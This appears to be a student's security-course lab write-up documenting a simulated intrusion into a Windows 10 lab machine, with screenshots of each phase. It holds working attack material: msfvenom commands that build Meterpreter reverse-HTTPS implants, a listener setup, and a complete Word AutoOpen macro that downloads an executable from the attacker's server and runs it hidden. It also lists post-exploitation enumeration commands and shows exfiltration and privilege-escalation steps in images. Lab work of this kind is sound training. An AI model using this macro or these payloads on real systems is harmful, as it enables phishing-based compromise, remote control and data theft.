# SEC 335 - Week 6 - 10/04/2026

<h1> Phase 0: RAT Development </h1>
<h3> Objective: Create a malicious macro in Microsoft Word that downloads and executes a payload, demonstrating the technique threat actors use in phishing campaigns.
</h3>

<h1> Phase 0: Documentation </h1>

<h3> RAT 1</h3>
<img width="1162" height="610" alt="image" src="https://github.com/user-attachments/assets/17c60193-f6e7-41c2-a98a-aca668bd2e21" />

```shell

msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.34 LPORT=12001 -f exe -o rat1.exe

```

<h3> RAT 2</h3>
<img width="1294" height="667" alt="image" src="https://github.com/user-attachments/assets/67b6f297-505f-4577-8978-ec236ae7a705" />


```shell

msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.34 LPORT=12002 -f exe -o rat2.exe

```

<h3> Setting up listener </h3>

<img width="907" height="380" alt="image" src="https://github.com/user-attachments/assets/50ebd82c-993b-4e3e-9ceb-b4705b0a7b19" />

```shell

msfconsole

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.34
set LPORT 12001
run

```

<h1> Phase 1: RAT Development </h1>
<h3> Objective: Establish a foothold on the Windows 10 target as the user champuser, simulating a social engineering attack vector where a malicious Microsoft Word document triggers an automatic download and execution of the RAT.
</h3>

<h1> Phase 1: Documentation </h1>
<h3> Exfiltrating RAT 1</h3>
<img width="645" height="471" alt="image" src="https://github.com/user-attachments/assets/7858272e-9f5c-470e-9ff8-e3230f00d599" />

```shell
python3 -m http.server 8000
```

<img width="1283" height="882" alt="image" src="https://github.com/user-attachments/assets/3fff000b-6086-4848-9d0c-298930c19f32" />

```Macro

Sub AutoOpen()
    Dim objShell As Object
    Dim objHTTP As Object
    Dim objStream As Object
    Dim strPath As String
    Dim strURL As String
    
    ' --- CONFIGURATION ---
    ' REPLACE THIS WITH YOUR ACTUAL IP ADDRESS AND RAT NAME
    strURL = "http://10.0.17.34:8000/rat1.exe"
    strPath = Environ("USERPROFILE") & "\Documents\launcher.exe"
    ' ---------------------

    ' 1. Validate URL
    If InStr(strURL, "YOUR_ACTUAL_IP") > 0 Then
        MsgBox "ERROR: You must replace YOUR_ACTUAL_IP with your real IP address.", vbCritical
        Exit Sub
    End If
    
    On Error GoTo ErrHandler
    
    ' 2. Download File
    Set objHTTP = CreateObject("MSXML2.XMLHTTP")
    objHTTP.Open "GET", strURL, False
    objHTTP.Send
    
    If objHTTP.Status <> 200 Then
        MsgBox "Download Failed. HTTP Status: " & objHTTP.Status, vbCritical
        Exit Sub
    End If
    
    ' 3. Save File
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Type = 1 ' adTypeBinary
    objStream.Open
    objStream.Write objHTTP.ResponseBody
    objStream.Position = 0
    objStream.SaveToFile strPath, 2 ' adSaveCreateOverWrite
    objStream.Close
    
    ' 4. Verify File Exists
    If Dir(strPath) = "" Then
        MsgBox "CRITICAL: File was not saved to disk.", vbCritical
        Exit Sub
    End If
    
    ' 5. Run File
    Set objShell = CreateObject("WScript.Shell")
    ' Use cmd /c to ensure proper batch execution
    objShell.Run "cmd /c """ & strPath & """", 0, False
    
    Exit Sub

ErrHandler:
    MsgBox "ERROR " & Err.Number & ": " & Err.Description, vbCritical
End Sub

```

<img width="725" height="698" alt="image" src="https://github.com/user-attachments/assets/01d14df4-31b5-40e4-bda8-7e3ff63dc50f" />

<img width="920" height="572" alt="image" src="https://github.com/user-attachments/assets/59d036de-d6ee-490c-b395-89beb429d8c3" />

<img width="1603" height="447" alt="image" src="https://github.com/user-attachments/assets/5c6371dd-bbdd-4539-9367-686a38803922" />

<h1> Phase 2: Host Enumeration and Data Staging </h1>
<h3> Objective: Perform comprehensive reconnaissance on the Windows 10 host using a mix of Meterpreter modules and custom scripting.
</h3>

<h1> Phase 2: Documentation </h1>
<img width="1562" height="984" alt="image" src="https://github.com/user-attachments/assets/afdb08e0-703d-4519-9928-97df5c73abd0" />

| Meterpreter Module         | Command                                        | Information Retrieved                                |
| -------------------------- | ---------------------------------------------- | ---------------------------------------------------- |
| Share Enumeration          | `run post/windows/gather/enum_shares`          | Windows network shares                               |
| Patch Enumeration          | `run post/windows/gather/enum_patches`         | Installed Windows patches and updates                |
| Service Enumeration        | `run post/windows/gather/enum_services`        | Windows services and their configurations            |
| Logged-On User Enumeration | `run post/windows/gather/enum_logged_on_users` | Current and recently logged-on users                 |
| Application Enumeration    | `run post/windows/gather/enum_applications`    | Installed applications and versions                  |

<h2> 1. Network Shares </h2>
<img width="992" height="489" alt="image" src="https://github.com/user-attachments/assets/a8862834-57e4-4297-b608-4bfa5acc2505" />

```shell
run post/windows/gather/enum_shares
```

<h2> 2. Installed Patches </h2>
<img width="1170" height="426" alt="image" src="https://github.com/user-attachments/assets/712172e9-5872-4fcd-a3e6-7f652e73b000" />

```shell
run post/windows/gather/enum_patches
```

<h2> 3. Windows Services </h2>
<img width="1598" height="873" alt="image" src="https://github.com/user-attachments/assets/7735bd30-a8d4-4e41-858e-7a625d8dd3e3" />

```shell
run post/windows/gather/enum_services
```

<h2> 4. Logged-On Users </h2>
<img width="1220" height="806" alt="image" src="https://github.com/user-attachments/assets/92ae15b8-259d-402e-bfae-4edacb54249a" />

```shell
run post/windows/gather/enum_logged_on_users
```

<h2> 5. Installed Applications </h2>
<img width="1284" height="944" alt="image" src="https://github.com/user-attachments/assets/388a24e8-e5b6-45c5-a208-d6f438e97f5c" />

```shell
run post/windows/gather/enum_applications
```

<h3> Running Enumeration.ps1 </h3>
<img width="1063" height="677" alt="image" src="https://github.com/user-attachments/assets/90cb0388-91b9-4d5c-a3a1-17c72cec62f1" />
<img width="643" height="436" alt="image" src="https://github.com/user-attachments/assets/da071dad-a09b-4cab-b520-766999a8730e" />
<h3> Compression and Exfiltration of "enumeration.ps1" Enumerated Information </h3>
<img width="1276" height="613" alt="image" src="https://github.com/user-attachments/assets/3bdc3bd0-7995-44a4-9919-277b7ead3159" />
<img width="1186" height="481" alt="image" src="https://github.com/user-attachments/assets/4ffb1bb2-0121-45b1-a373-b5efd5549fdc" />


<h1> Phase 3: Non-Standard Data Exfiltration </h1>
<h3> Objective: Exfil the consolidated log file using a protocol other than HTTP/HTTPS to evade standard network monitoring. Note, other than HTTPS doesn’t mean you can’t use OpenSSL/TLS.
</h3>

<h1> Phase 3: Documentation </h1>
<img width="1107" height="650" alt="image" src="https://github.com/user-attachments/assets/8c5cae7e-9cd1-42a0-8326-8852fd6f15f0" />
<img width="918" height="615" alt="image" src="https://github.com/user-attachments/assets/a145cf72-552b-479e-a2f4-3601f8976e2a" />
<img width="1344" height="823" alt="image" src="https://github.com/user-attachments/assets/04c02c7b-986e-4d86-8fa3-64a163c60189" />
<img width="1288" height="483" alt="image" src="https://github.com/user-attachments/assets/726ee99b-1cf6-4b4d-8a77-3d20e51c00f8" />

<h1> Phase 4:  Local Privilege Escalation (LPE) </h1>
<h3> Objective: Identify a local vulnerability, exploit it to gain SYSTEM privileges, and verify access from the attacker's machine. </h3>

<h1> Phase 4: Documentation </h1>
<img width="1571" height="939" alt="image" src="https://github.com/user-attachments/assets/efdba3c8-e9c8-4b03-b73f-d33f677604b4" />

<img width="1197" height="700" alt="image" src="https://github.com/user-attachments/assets/13ca80dc-3770-4067-b2a0-c88292bc071d" />

<img width="898" height="496" alt="image" src="https://github.com/user-attachments/assets/f8d55927-e2d5-4328-aff7-47f81e20f1aa" />



<img width="1184" height="436" alt="image" src="https://github.com/user-attachments/assets/c49eb358-e062-464c-b3b0-1c45750bf794" />


<img width="1597" height="1004" alt="image" src="https://github.com/user-attachments/assets/68ea3179-4c84-4f76-96ab-0b440604faf7" />


<img width="1589" height="903" alt="image" src="https://github.com/user-attachments/assets/6c1ef4a5-0e2d-4499-a7f8-2d981bf84374" />


